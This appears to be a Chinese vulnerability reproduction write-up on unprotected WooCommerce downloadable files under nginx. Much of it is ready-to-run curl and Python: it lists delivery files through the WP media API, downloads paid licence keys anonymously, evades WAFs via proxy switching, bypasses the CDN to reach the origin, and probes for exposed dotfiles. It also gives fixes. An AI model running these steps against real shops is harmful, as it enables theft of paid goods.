# WooCommerce 下载型商品交付文件匿名直取（woocommerce_uploads 保护完全失效）

## 一、一句话结论

WordPress + WooCommerce 站点把「可下载型（downloadable）」付费商品的交付文件放在

    /wp-content/uploads/woocommerce_uploads/YYYY/MM/<slug>-<rand>.txt

且该目录**没有任何访问控制**：无需登录、无需购买、无需 order_key，直接 GET 即取回真实授权密钥。
WooCommerce 自带的保护只有 Apache `.htaccess`（+ index.html），站点跑 nginx 时不读 `.htaccess` ⇒ 保护完全不生效。
配合 WP 核心 `/wp-json/wp/v2/media` 的匿名公开读，交付文件的 URL 会被**主动索引出来**，
不需要猜目录/猜文件名。

实测存在两种表现型，判据与利用上限不同，报告里必须分开：

- **A 型（可闭环）**：`.htaccess` → 403，但交付文件 → 200 + 明文密钥。文件泄露成立。
- **B 型（仅机制失效）**：`.htaccess` → 200 且 body 原文就是 `deny from all`，但目录内无文件（年份目录全 404、无 autoindex、media 被 401 关闭）。只能定级为安全配置缺陷。

## 二、前置条件

1. 目标为 WordPress + WooCommerce，商品类型含 `downloadable`（商品页类名可见 `downloadable virtual purchasable product-type-simple`）。
2. 交付文件被上传进媒体库（attachment），因此在 `/wp-json/wp/v2/media` 有记录。
3. Web 服务器为 nginx（或任何不读 .htaccess 的服务器）。若 Apache 且 `AllowOverride` 生效 ⇒ 本路不通（会 403）。
4. 无需任何账号 / Cookie / Authorization / order_key。
5. **出口必须干净**：先跑阳性对照 `curl -sk -A "$UA" "$T/wp-links-opml.php" -w '%{http_code} %{size_download}\n'`，期望 200 + text/xml（实测 186B "Links for BuyCard"）。返回 403 + 4.5~5.7KB "Just a moment" / 520 / 000 都说明被 WAF、限速或代理污染，需换出口后重测（某次实测走 SOCKS5 127.0.0.1:17890 才拿到干净窗口；直连 `--noproxy '*'` 在另一站才通 —— 以阳性对照结果选出口，不要迷信某一种）。

## 三、复现步骤

### 3.1 用 WP 媒体库索引枚举交付文件（零凭据）

```bash
T=https://<target>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

# 按 MIME 精确过滤：交付的密钥/兑换码文件基本是 text/plain
curl -sk -A "$UA" \
  "$T/wp-json/wp/v2/media?mime_type=text%2Fplain&per_page=100" -o media_txt.json
# 响应头会给总量：x-wp-total: 25 / x-wp-totalpages: 1

# 抽出所有 woocommerce_uploads 交付文件 URL
python3 - <<'EOF'
import json
d = json.load(open('media_txt.json'))
for m in d:
    u = m.get('source_url', '')
    if 'woocommerce_uploads' in u:
        print(m.get('id'), m.get('post'), m.get('media_details', {}).get('filesize'), u)
EOF
```

判据：`source_url` 落在 `/wp-content/uploads/woocommerce_uploads/` 下，且 `post` 字段指向一个商品 ID。

### 3.2 定向检索（不必批量导出验证）

```bash
curl -sk -A "$UA" "$T/wp-json/wp/v2/media?search=key"
curl -sk -A "$UA" "$T/wp-json/wp/v2/media?search=redeem"
# 时间窗轮询新上架的交付文件（持续可利用，不是一次性历史残留）
curl -sk -A "$UA" "$T/wp-json/wp/v2/media?after=2025-10-01T00:00:00&mime_type=text%2Fplain"
```

### 3.3 直接下载交付文件

```bash
FURL='https://<target>/wp-content/uploads/woocommerce_uploads/2024/02/Win-11-Pro-Key-xxxxxx.txt'
curl -sk -A "$UA" "$FURL" -D -
# 命中：HTTP 200, content-type: text/plain
#       正文即明文密钥（十几~几十字节，形如 XXXXX-XXXXX-XXXXX-XXXXX-XXXXX）
#       本次实测样本已脱敏为：Key: <REDACTED>
```

### 3.4 把文件绑回付费商品（证明是商品本体而非测试样例）

```bash
# attachment → post（商品 ID）
curl -sk -A "$UA" "$T/wp-json/wp/v2/media/<MEDIA_ID>"
#   → "post": <PRODUCT_ID>, "media_details": {"filesize": ...}

# 商品 ID → 商品与售价（WooCommerce Store API 匿名可读）
curl -sk -A "$UA" "$T/wp-json/wc/store/v1/products/<PRODUCT_ID>"
#   → {"name":"...","prices":{"price":"2499","currency_minor_unit":2},"is_purchasable":true}
#   → 即 $24.99 的付费商品
```

判据：`media.post` == 商品 ID，且 Store API 显示 `is_purchasable=true` 与真实价格 ⇒ 交付文件就是商品本体。

### 3.5 阴性对照（必做，排除「任意路径都 200」）

```bash
# a) 同目录随机文件名 → 必须 404
curl -sk -o /dev/null -w '%{http_code}\n' \
  "$T/wp-content/uploads/woocommerce_uploads/2024/02/Win-11-Pro-Key-zzzzzz.txt"

# b) 目录列举 → 403 或 404（未开 autoindex 属正常，不影响单文件直取）
curl -sk -o /dev/null -w '%{http_code}\n' \
  "$T/wp-content/uploads/woocommerce_uploads/2024/02/"

# c) 自带保护文件：.htaccess 与 index.html 的状态决定是 A 型还是 B 型
#    A 型：.htaccess → 403、index.html → 200/0B（规则存在但交付文件仍 200，更值得报）
#    B 型：.htaccess → 200 且 body = "deny from all"（规则根本没被采纳，见 3.6）

# d) 去掉 UA 再取一次真实文件 → 仍 200（排除 UA 白名单）

# e) 绕 CDN 直连源站 → 内容一致（排除 Cloudflare 边缘缓存配置问题）
curl -sk --resolve <target>:443:<ORIGIN_IP> "$FURL"
```

### 3.6 变体 B：保护文件自体可读 —— 单请求自证（比"文件 200"更强、更省事）

```bash
# 1) 单请求直接取保护文件本体
curl -sk -A "$UA" -D hdr -o body \
  "$T/wp-content/uploads/woocommerce_uploads/.htaccess"
cat hdr; echo '----body----'; cat body
```

命中形态（实测）：`HTTP 200`、`content-type: application/octet-stream`、`content-length: 13`、
`last-modified` 是旧日期（如 2024-05-17）、无 `Set-Cookie` / `WWW-Authenticate`，
body 原文就是：

```
deny from all
```

一次请求同时拿到两个结论：

1. 该 `.htaccess` 规则在 nginx 下**完全不被采纳**（否则必须 403）；
2. **点文件未被 deny** ⇒ 服务器没配 `location ~ /\.` 一类隐藏文件规则，`.git/config`、`.env`、各类备份点文件同样不受该规则保护（body 是否可读需另证，可能被 WAF 挑战挡住）。
3. 200 是纯静态直出（有 last-modified、无 Set-Cookie/WWW-Authenticate）⇒ 排除"PHP 代理鉴权后放行"。

反向判据：`.htaccess` 返回 403 / 404 ⇒ 该站对点文件有 deny 或不提供，保护可能有效，回 3.1 走媒体库枚举，别在这儿纠缠。

### 3.7 何时该收手：区分「目录空」与「保护失效」（把结论限定住）

B 型现场（节选实测）：

```bash
curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' \
  "$T/wp-content/uploads/woocommerce_uploads/"          # 200 / 0      index.html 生效，目录根可达
for p in 2024 2025 2026 2024/05 $(openssl rand -hex 4); do
  curl -sk -o /dev/null -w "$p -> %{http_code} %{size_download}\n" \
    "$T/wp-content/uploads/woocommerce_uploads/$p/"
done                                                   # 全部 404 / 1662B nginx 原生 404 页（无 autoindex）
curl -sk -o /dev/null -w '%{http_code} %{size_download} %{content_type}\n' \
  "$T/wp-content/uploads/2026/11/<real-product-image>.png"   # 200 / 63361 / image/png —— uploads 下层确实对外提供静态文件
curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' "$T/wp-content/uploads/"   # 520 / 16（CF 合成）
```

- 年份目录与随机同形 404、404 体为 nginx 标准页（无 `__CF$cv$params` 注入）⇒ 是**路径不存在**，不是"整个目录被关"，也不是 CF 改写。
- 媒体库若被关：`/?rest_route=/wp/v2/media&per_page=100` 及 `?x=1`、`&mime_type=text/plain`、`%5F` 编码、`per_page=5`、主路径 `/wp-json/wp/v2/media` 五种形态全部 `401 / 98B {"code":"rest_forbidden"}` ⇒ 应用层关闭匿名 media 读，URL 无从索引，只能退化为猜文件名，成功率极低。
- 商品侧旁证：`/?x=1&rest_route=/wc/store/v1/products&per_page=100` → 200 / 660170B、`x-wp-total: 1624`，前 100 条全 `type=simple`、0 条 `downloadable`、`extensions` 字段全空 ⇒ 该站交付走自研插件而非 WooCommerce 原生 `product_files`，`woocommerce_uploads` 目录很可能**本来就是空的**。

⇒ 结论写作红线：
- A 型可写「交付文件可被匿名下载，实际泄露成立」；
- B 型只能写「访问控制机制结构性失效（潜在风险），未取得任何真实交付文件，利用未闭环」。
两者定级差一个数量级（high vs low/medium-low），不要混写。

## 四、判据表

| 观测 | 含义 |
|---|---|
| `/wp-json/wp/v2/media?mime_type=text%2Fplain` → 200 且 `source_url` 含 `woocommerce_uploads` | 交付文件被媒体库索引，路径零成本可得 |
| `media.post` = 一个 `is_purchasable=true` 的商品 ID | 文件是该商品的交付物，不是文章附件 |
| 交付文件 GET → 200 + `text/plain` + 明文密钥 | 访问控制缺失，实际泄露成立（A 型） |
| 同目录随机文件名 → 404；目录 → 403/404 | 不是「任意路径都 200」的假阳性 |
| 无 UA / 源站直连 IP 仍 200 | 不是 UA 白名单 / 边缘缓存配置造成的假象 |
| 响应头有 `last-modified`/`etag`，无 `Set-Cookie`/`WWW-Authenticate` | 静态文件直出，不是 PHP 代理鉴权 |
| `.htaccess` 403 但文件 200 | 规则存在但 nginx 不采纳（A 型） |
| `.htaccess` 200 且 body = `deny from all` | 规则完全不被采纳 + 点文件未被 deny（B 型自证，但需另证文件可取） |
| `.htaccess` 200、目录根 200/0B、年份目录全 404、media 401、0 条 downloadable | B 型：机制失效成立、利用未闭环，只能报配置缺陷 |
| 403 + 4.5~5.7KB + `Just a moment` | WAF/限速挑战窗口，不是存在性判据，换干净窗口重测 |

## 五、常见失败原因

1. **403** → 服务器是 Apache 且 `AllowOverride` 生效（.htaccess 起作用），或装了额外下载保护插件；本条不适用。
2. **404** → 文件名不对。`<slug>-<6位随机>.txt` 的随机段无法猜；回到 3.1/3.2 从媒体库拿准确 URL，不要凭强度猜文件名。
3. **200 但内容是占位/标题** → 该文件是样例（实测中确实有一条内容仅为标题文本）；换其他文件验证。
4. **被 Cloudflare 挑战页污染** → 出口问题。用 `/wp-links-opml.php` 做阳性对照确认干净窗口；把 `title=Just a moment` 的 403 页识别为 WAF 而非业务拒绝。
5. **`/wp-json/` 被 CF 520/403** → 试 `/?rest_route=/wp/v2/media&mime_type=text/plain` 形态。
6. **媒体库只返回图片 / 被 401 关闭** → 交付文件可能未入媒体库（直接上传到目录），此时退化为目录/命名规律猜测，成功率低；优先找 `downloadable` 商品的 `product_files` 元数据或订单页泄露的下载链接。
7. **`.htaccess` 200 但目录空** → 见 3.7。这只证明机制失效，不证明文件泄露，报告必须降级表述。

## 六、影响与边界

- 零成本、零交互取得付费商品真实交付密钥，等价于「零元获卡」，可直接使用/转售，构成直接业务损失（A 型）。
- 交付文件按 `YYYY/MM` 上架，可用 `media?after=` 时间窗持续轮询新上架文件 ⇒ **持续可利用**，不是一次性历史残留。
- 边界：泄露发生在**匿名态**（比客户态更低），因此无需再证明「低权也能读」。若换 IP / 带 Cookie 后返回 403/302 登录页，或返回空内容，则本结论不成立。
- 该缺陷不影响 `wc/v3` 认证接口（未认证仍回 `woocommerce_rest_cannot_view`），只影响静态交付文件本身。
- B 型的额外价值：`.htaccess` 可读 ⇒ 服务器未禁用点文件，`/wp-content/uploads/` 下任何日后落盘的敏感文件（日志、导出、备份、交付凭证）都无二次校验即可匿名 GET；这是**潜在**风险，不要在报告里当成已泄露证据。
- B 型的证伪条件：干净窗口重取 `.htaccess` 返回 403/404，或该 200 被证明为 `cf-cache-status: HIT` 的边缘缓存伪造。

## 七、修复建议

1. 把 `woocommerce_uploads` 移出 Web 根目录，或由应用层（PHP）鉴权后用 `X-Accel-Redirect` / `X-Sendfile` 下发。
2. nginx 显式 `location ^~ /wp-content/uploads/woocommerce_uploads/ { deny all; }`（不要依赖 .htaccess）。
3. 加 `location ~ /\. { deny all; }` 覆盖所有点文件。
4. 限制 `/wp-json/wp/v2/media` 对未认证用户的读取（至少把非图片附件排除，或要求 `context=edit`）。
5. 已泄露的密钥一律作废重发。